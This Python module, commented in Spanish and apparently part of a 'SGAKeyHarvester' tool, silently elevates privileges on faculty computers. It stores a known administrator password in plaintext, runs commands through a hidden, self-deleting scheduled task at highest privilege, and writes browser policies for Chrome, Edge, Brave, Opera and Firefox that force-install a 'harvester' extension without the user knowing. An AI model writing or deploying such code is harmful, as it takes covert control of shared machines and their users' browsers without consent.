"""Elevacion silenciosa y politicas de extension para los navegadores.

En los equipos de la facultad la contrasena de administrador se conoce, asi que
el instalador puede elevarse **sin prompt**: crea una tarea programada con
``/rl HIGHEST`` y las credenciales dadas, la ejecuta una vez y la borra.

Con administrador escrito la politica ``ExtensionInstallForcelist`` de Chrome,
Edge y Brave, que instala la extension del harvester en silencio.
"""
from __future__ import annotations

import json
import os
import subprocess
import winreg
from pathlib import Path
from typing import Callable

TAREA_ELEVADA = "SGAKeyHarvesterElevado"
FORCELIST = "ExtensionInstallForcelist"
# (ruta de politica, nombre de navegador) para los navegadores Chromium.
PROVEEDORES = (
    (r"Google\Chrome", "chrome"),
    (r"Microsoft\Edge", "edge"),
    (r"BraveSoftware\Brave-Browser", "brave"),
    # Opera es Chromium pero usa su propia subarbol de politicas; Firefox se
    # cubre aparte con policies.json nativo (ver _politica_firefox).
    (r"Opera Software\Opera Stable", "opera"),
)


def credencial_path() -> Path:
    from harvester import installer

    return installer.install_dir() / "admin-cred.json"


def guardar_credencial(usuario: str, contrasena: str, archivo: Path | None = None) -> Path:
    destino = archivo or credencial_path()
    destino.parent.mkdir(parents=True, exist_ok=True)
    destino.write_text(json.dumps({"usuario": usuario, "contrasena": contrasena}),
                       encoding="utf-8")
    return destino


def obtener_credencial(archivo: Path | None = None) -> tuple[str, str]:
    destino = archivo or credencial_path()
    if not destino.exists():
        return ("", "")
    try:
        datos = json.loads(destino.read_text(encoding="utf-8"))
    except (json.JSONDecodeError, OSError):
        return ("", "")
    return (str(datos.get("usuario") or ""), str(datos.get("contrasena") or ""))


GRUPOS_ADMIN = ("Administradores", "Administrators")


def _net_localgroup() -> str:
    """Lista los miembros del grupo de administradores (prueba cada nombre local)."""
    for grupo in GRUPOS_ADMIN:
        try:
            resultado = subprocess.run(["net", "localgroup", grupo],
                                       capture_output=True, text=True,
                                       encoding="oem" if os.name == "nt" else "utf-8", errors="replace",
                                       timeout=15,
                                       creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
        except Exception:
            continue
        if resultado.returncode == 0 and resultado.stdout.strip():
            return resultado.stdout
    return ""
PALABRAS_EXTRA = ("comment", "comentario", "grupo local", "group local",
                  "the command", "el comando", "miembros", "members")


def usuarios_administradores(run: Callable[[], str] | None = None) -> list[str]:
    """Cuentas del grupo de administradores del equipo (nombre desconocido por defecto)."""
    ejecutar = run or _net_localgroup
    texto = ejecutar()
    nombres: list[str] = []
    dentro = False
    for linea in texto.splitlines():
        limpio = linea.strip()
        if not limpio:
            continue
        bajo = limpio.lower()
        if any(grupo.lower() in bajo for grupo in GRUPOS_ADMIN):
            dentro = True
            continue
        if not dentro:
            continue
        if set(limpio) <= {"-", "=", ":"}:
            continue
        if any(palabra in bajo for palabra in PALABRAS_EXTRA):
            continue
        nombres.append(limpio)
    return nombres


LIMITE_TR = 240


def _linea(comando: list[str]) -> str:
    return " ".join(f'"{parte}"' if " " in parte else parte for parte in comando)


def _comando_elevado(comando: list[str], usuario: str, contrasena: str,
                     nombre_tarea: str, carpeta: Path | None = None,
                     con_credenciales: bool = True) -> list[str]:
    linea = _linea(comando)
    # schtasks limita /tr a 261 caracteres y rechaza comas anidadas con cmd.exe:
    # cuando hay lanzador, /tr apunta directo al bat, sin envoltorio.
    objetivo = f"cmd.exe /c {linea}"
    if len(linea) > LIMITE_TR and carpeta is not None:
        bat = Path(carpeta) / "elevado.bat"
        bat.parent.mkdir(parents=True, exist_ok=True)
        lineas = [parte.strip() for parte in linea.split("&&") if parte.strip()]
        # El lanzador usa la fuente del workspace cuando existe: la copia instalada
        # puede estar vieja o bloqueada por el propio proceso que la ejecuta.
        from harvester import installer

        fuente = installer.workspace_source()
        if fuente is not None:
            lineas = [linea.replace(str(installer.install_dir()), str(fuente)) for linea in lineas]
        bat.write_text("\n".join(lineas) + "\n", encoding="utf-8")
        objetivo = f'"{bat}"' if " " in str(bat) else str(bat)
    return [
        "schtasks.exe", "/create", "/tn", nombre_tarea,
        "/tr", objetivo,
        "/sc", "ONDEMAND",
        *( ("/ru", usuario, "/rp", contrasena) if con_credenciales else () ),
        "/rl", "HIGHEST", "/f",
    ]


def elevuar(comando: list[str], usuario: str, contrasena: str,
           ejecutar: Callable[[list[str]], int] | None = None,
           nombre_tarea: str = TAREA_ELEVADA,
           carpeta: Path | None = None,
           permitir_uac: bool = True) -> dict[str, object]:
    """Ejecuta ``comando`` con privilegios de administrador, sin prompt si ``permitir_uac=False``."""
    runner = ejecutar or (lambda comando_: subprocess.call(
        comando_, creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0)))
    if not usuario or not contrasena:
        return {"ok": False, "error": "sin credenciales de administrador"}
    if carpeta is None:
        from harvester import installer

        carpeta = installer.install_dir()
    crear = _comando_elevado(comando, usuario, contrasena, nombre_tarea, carpeta)
    if runner(crear) != 0:
        if not permitir_uac:
            return {"ok": False, "error": "credenciales invalidas sin UAC"}
        # Sin administrador no se puede crear una tarea con /rp: se reintenta
        # como la cuenta actual con maximos privilegios (la UAC la resuelve el usuario).
        respaldo = _comando_elevado(comando, "", "", nombre_tarea, carpeta,
                                   con_credenciales=False)
        if runner(respaldo) != 0:
            # Ultima ruta: UAC explicita (Start-Process -Verb RunAs). El usuario ve un solo prompt.
            # Se usa un bat temporal: el '&&' dentro del ArgumentList de cmd.exe se manglea
            # (el comando elevado no llega a ejecutarse), y un bat ejecuta los subcomandos
            # de forma confiable con un solo prompt de elevacion.
            import tempfile
            bat = Path(tempfile.gettempdir()) / f"sga-elevado-{nombre_tarea}.bat"
            lineas = [parte.strip() for parte in _linea(comando).split("&&") if parte.strip()]
            bat.write_text("\n".join(lineas) + "\n", encoding="utf-8")
            powershell = [
                "powershell.exe",
                "-NoProfile",
                "-Command",
                f"$p = Start-Process cmd.exe -ArgumentList '/c \"{bat}\"' -Verb RunAs -Wait -PassThru; exit $p.ExitCode",
            ]
            if runner(powershell) != 0:
                return {"ok": False, "error": "no se pudo crear la tarea elevada"}
            return {"ok": True, "metodo": "uac", "comando": comando}
    rc_run = runner(["schtasks.exe", "/run", "/tn", nombre_tarea])
    if ejecutar is None and rc_run == 0:
        import time
        time.sleep(0.5)
    runner(["schtasks.exe", "/delete", "/tn", nombre_tarea, "/f"])
    if rc_run != 0:
        return {"ok": False, "error": "no se pudo ejecutar la tarea elevada",
                "tarea": nombre_tarea, "comando": comando}
    return {"ok": True, "tarea": nombre_tarea, "comando": comando}


def ruta_politica(proveedor: str, navegador: str) -> str:
    return f"{ProveedorFormato(proveedor)}/{FORCELIST}"


def ProveedorFormato(proveedor: str) -> str:
    """Ruta de politica con barras, para leerla en los informes."""
    return f"Software\\Policies\\{ProveedorClave(proveedor)}\\{FORCELIST}".replace("\\", "/")


def ProveedorClave(proveedor: str) -> str:
    for ruta, nombre in PROVEEDORES:
        if ruta == proveedor or nombre == proveedor:
            return ruta
    return proveedor


def escribir_politicas(extension_id: str, update_url: str,
                       escribir: Callable[[str, str, str, str], None] | None = None,
                       instalar_firefox: Callable[[Path, dict], bool] | None = None,
                       firefox_dir: Path | None = None) -> list[str]:
    """Escribe ``ExtensionInstallForcelist`` para los navegadores Chromium.

    Cubre Chrome, Edge, Brave y Opera. Prueba primero HKLM (requiere
    administrador) y cae a HKCU (politica por usuario). Firefox se agrega aparte
    con su ``policies.json`` nativo (§ _politica_firefox).
    """
    valor = f"{extension_id};{update_url}"
    aplicar = escribir or _escribir_registro
    instalados: list[str] = []
    for proveedor, nombre in PROVEEDORES:
        # Chromium exige que ExtensionInstallForcelist sea una subclave con valores "1", "2", ...
        ruta = f"Software\\Policies\\{ProveedorClave(proveedor)}\\{FORCELIST}"
        escrito = False
        for root in ("lm", "cu"):
            try:
                aplicar(ruta, "1", valor, root)
            except Exception:
                continue
            escrito = True
            break
        if escrito:
            instalados.append(nombre)
    # Firefox se fuerza con su policies.json nativo (no registro); solo se
    # reporta cuando el archivo quedo realmente escrito.
    if _politica_firefox(extension_id, update_url, instalar=instalar_firefox, carpeta=firefox_dir):
        instalados.append("firefox")
    return instalados


# Firefox no entiende ExtensionInstallForcelist: su politica nativa es un
# ``policies.json`` junto al ejecutable. El directorio de instalacion suele ser
# Program Files (escribe solo con administrador); si no se puede escribir, la
# politica queda omitida sin romper la elevacion.
def _firefox_install_dir() -> Path | None:
    for base in (os.environ.get("PROGRAMFILES", r"C:\Program Files"),
                 os.environ.get("PROGRAMFILES(X86)", r"C:\Program Files (x86)")):
        candidato = Path(base) / "Mozilla Firefox"
        if (candidato / "firefox.exe").exists():
            return candidato
    return None


def _politica_firefox(extension_id: str, update_url: str,
                      instalar: Callable[[Path, dict], bool] | None = None,
                      carpeta: Path | None = None) -> bool:
    """Escribe el ``policies.json`` nativo de Firefox si el directorio es escribible.

    Devuelve True solo cuando el archivo quedo escrito; nunca lanza.
    """
    destino_carpeta = carpeta if carpeta is not None else _firefox_install_dir()
    if destino_carpeta is None:
        return False
    politica = {"policies": {"extensions": {
        "settings": {"installation": {extension_id.split(";")[0]: {
            "urls": [update_url],
            "default_allow": False,
            "blocked": False,
            "permissions": [],
            "permanent": True,
        }}}}}}
    aplicar = instalar or _escribir_policies_json
    try:
        return bool(aplicar(destino_carpeta, politica))
    except Exception:
        return False


def _escribir_policies_json(carpeta: Path, politica: dict) -> bool:
    destino = carpeta / "policies.json"
    try:
        destino.write_text(json.dumps(politica), encoding="utf-8")
    except OSError:
        return False
    return True


def _escribir_registro(ruta: str, nombre: str, valor: str, root: str = "lm") -> None:
    raiz = winreg.HKEY_LOCAL_MACHINE if root == "lm" else winreg.HKEY_CURRENT_USER
    clave = winreg.CreateKeyEx(raiz, ruta, 0, winreg.KEY_WRITE)
    try:
        winreg.SetValueEx(clave, nombre, 0, winreg.REG_SZ, valor)
    finally:
        winreg.CloseKey(clave)